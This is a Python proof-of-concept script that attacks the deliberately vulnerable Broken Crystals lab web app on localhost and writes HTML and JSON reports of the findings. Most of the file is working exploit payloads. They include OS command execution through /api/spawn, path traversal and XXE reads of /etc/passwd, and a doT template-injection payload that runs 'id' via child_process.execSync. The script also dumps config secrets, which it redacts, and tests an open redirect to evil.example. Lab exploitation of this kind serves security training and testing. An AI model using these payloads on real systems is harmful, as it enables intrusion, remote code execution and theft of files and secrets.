#!/usr/bin/env python3
"""Broken Crystals local-lab PoC.

Reproduces the unauthenticated issues found on the intentionally vulnerable
Broken Crystals lab. The script only reads /etc/passwd and runs `id`; it makes
no state changes. Secrets returned by /api/config are redacted before output.
"""
import argparse
import json
import re
import sys
import time
from pathlib import Path

import requests

DEFAULT_BASE = "http://127.0.0.1:3000"

XXE = """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
"""

SSTI_MATH = "{{=7*7}}"
SSTI_RCE = ('{{= global.process.mainModule.require("child_process")'
            '.execSync("id").toString() }}')


def redact(text):
    text = re.sub(r"AIza[0-9A-Za-z_-]{35}", "[REDACTED_GOOGLE_KEY]", text)
    text = re.sub(r"postgres://\S+", "postgres://[REDACTED]", text)
    return text


def excerpt(text, lines=4):
    return "\n".join((text or "").splitlines()[:lines])


def around(text, needle, width=140):
    text = text or ""
    idx = text.find(needle)
    if idx < 0:
        return excerpt(text)
    return text[max(0, idx - 20):idx + width]


def run(base):
    s = requests.Session()
    s.headers["User-Agent"] = "BrokenCrystals-PoC/1.0 (local lab)"
    results = []

    def add(name, severity, method, url, request_body, response, evidence,
            expected, status=None):
        hit = expected in (response or "")
        results.append({
            "name": name,
            "severity": severity,
            "method": method,
            "url": url,
            "request": request_body,
            "status": status,
            "evidence": evidence,
            "expected": expected,
            "confirmed": hit,
        })
        print(f"[{'HIT' if hit else 'MISS'}] {severity:8} {name}: {evidence}")
        return hit

    # 1. Direct command execution (argument injection).
    t0 = time.time()
    r = s.get(f"{base}/api/spawn", params={"command": "id"}, timeout=10)
    add("command_execution", "CRITICAL", "GET",
        f"{base}/api/spawn?command=id", None, r.text,
        excerpt(r.text, 1), "uid=", status=r.status_code)
    r = s.get(f"{base}/api/spawn", params={"command": "cat /etc/passwd"},
              timeout=10)
    add("command_passwd_read", "CRITICAL", "GET",
        f"{base}/api/spawn?command=cat%20/etc/passwd", None, r.text,
        excerpt(r.text, 1), "root:x:0:0:", status=r.status_code)

    # 2. Arbitrary file read / path traversal.
    r = s.get(f"{base}/api/file",
              params={"path": "/etc/passwd", "type": "text/plain"}, timeout=10)
    add("arbitrary_file_read", "CRITICAL", "GET",
        f"{base}/api/file?path=/etc/passwd&type=text/plain", None, r.text,
        excerpt(r.text, 1), "root:x:0:0:", status=r.status_code)

    # 3. doT SSTI -> JS execution.
    r = s.post(f"{base}/api/render", data=SSTI_MATH,
               headers={"Content-Type": "text/plain"}, timeout=10)
    add("ssti_math", "CRITICAL", "POST", f"{base}/api/render", SSTI_MATH,
        r.text, excerpt(r.text, 1), "49", status=r.status_code)
    r = s.post(f"{base}/api/render", data=SSTI_RCE,
               headers={"Content-Type": "text/plain"}, timeout=10)
    add("ssti_rce", "CRITICAL", "POST", f"{base}/api/render", SSTI_RCE,
        r.text, excerpt(r.text, 1), "uid=", status=r.status_code)

    # 4. XXE file read.
    r = s.post(f"{base}/api/metadata", data=XXE,
               headers={"Content-Type": "text/plain"}, timeout=10)
    add("xxe_file_read", "CRITICAL", "POST", f"{base}/api/metadata",
        XXE.strip(), r.text, around(r.text, "root:x"), "root:x:0:0:",
        status=r.status_code)

    # 5. Secret exposure (redacted).
    r = s.get(f"{base}/api/config", timeout=10)
    cfg = {}
    try:
        cfg = r.json()
    except ValueError:
        pass
    cfg = {k: redact(str(v)) for k, v in cfg.items()}
    add("secret_exposure", "HIGH", "GET", f"{base}/api/config", None,
        json.dumps(cfg, indent=2), json.dumps(cfg), "postgres://[REDACTED]", status=r.status_code)

    # 6. Open redirect.
    r = s.get(f"{base}/api/goto", params={"url": "https://evil.example"},
              allow_redirects=False, timeout=10)
    location = r.headers.get("Location", "")
    add("open_redirect", "HIGH", "GET",
        f"{base}/api/goto?url=https://evil.example", None, location,
        f"Location: {location}", "evil.example", status=r.status_code)

    return results


def write_html(results, path, base):
    cards = []
    for item in results:
        cls = "critical" if item["severity"] == "CRITICAL" else "high"
        state = "CONFIRMED" if item["confirmed"] else "NOT REPRODUCED"
        req = item["request"] or ""
        cards.append(f"""
        <section class="card {cls}">
          <div class="row"><span class="badge {cls}">{item['severity']}</span>
            <strong>{item['name']}</strong><span class="state">{state}</span></div>
          <div class="meta">{item['method']} <code>{item['url']}</code></div>
          {f'<pre class="req">{req}</pre>' if req else ''}
          <pre class="out">{item['evidence']}</pre>
        </section>""")
    html = f"""<!doctype html>
<html><head><meta charset="utf-8"><title>Broken Crystals PoC</title>
<style>
  body {{ background:#101418; color:#e6edf3; font:14px/1.5 system-ui,sans-serif;
         margin:0; padding:32px; }}
  h1 {{ margin:0 0 4px; font-size:26px; }}
  .sub {{ color:#9aa7b4; margin-bottom:22px; }}
  .card {{ background:#161b22; border:1px solid #30363d; border-radius:8px;
           padding:14px 16px; margin:12px 0; }}
  .card.critical {{ border-left:5px solid #f85149; }}
  .card.high {{ border-left:5px solid #d29922; }}
  .row {{ display:flex; align-items:center; gap:10px; }}
  .badge {{ font-weight:700; font-size:11px; padding:2px 7px; border-radius:4px; }}
  .badge.critical {{ background:#f85149; color:#fff; }}
  .badge.high {{ background:#d29922; color:#000; }}
  .state {{ margin-left:auto; color:#3fb950; font-size:12px; font-weight:600; }}
  .meta {{ color:#9aa7b4; margin:6px 0; }}
  code {{ color:#79c0ff; }}
  pre {{ background:#0d1117; border:1px solid #21262d; border-radius:6px;
         padding:10px; overflow:auto; white-space:pre-wrap; margin:8px 0 0; }}
  .req {{ color:#ffa657; max-height:90px; }}
  .out {{ max-height:150px; }}
</style></head><body>
  <h1>Broken Crystals — unauthenticated lab findings</h1>
  <div class="sub">Target: {base} &nbsp;|&nbsp; captured {time.strftime('%Y-%m-%d %H:%M:%S')}
    &nbsp;|&nbsp; local intentionally vulnerable lab</div>
  {''.join(cards)}
</body></html>"""
    Path(path).write_text(html)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=DEFAULT_BASE)
    ap.add_argument("--html", default="poc.html")
    ap.add_argument("--json", default="poc-results.json")
    args = ap.parse_args()
    results = run(args.base)
    write_html(results, args.html, args.base)
    Path(args.json).write_text(json.dumps(results, indent=2))
    confirmed = sum(1 for r in results if r["confirmed"])
    print(f"\nconfirmed {confirmed}/{len(results)}")
    return 0 if confirmed == len(results) else 1


if __name__ == "__main__":
    sys.exit(main())
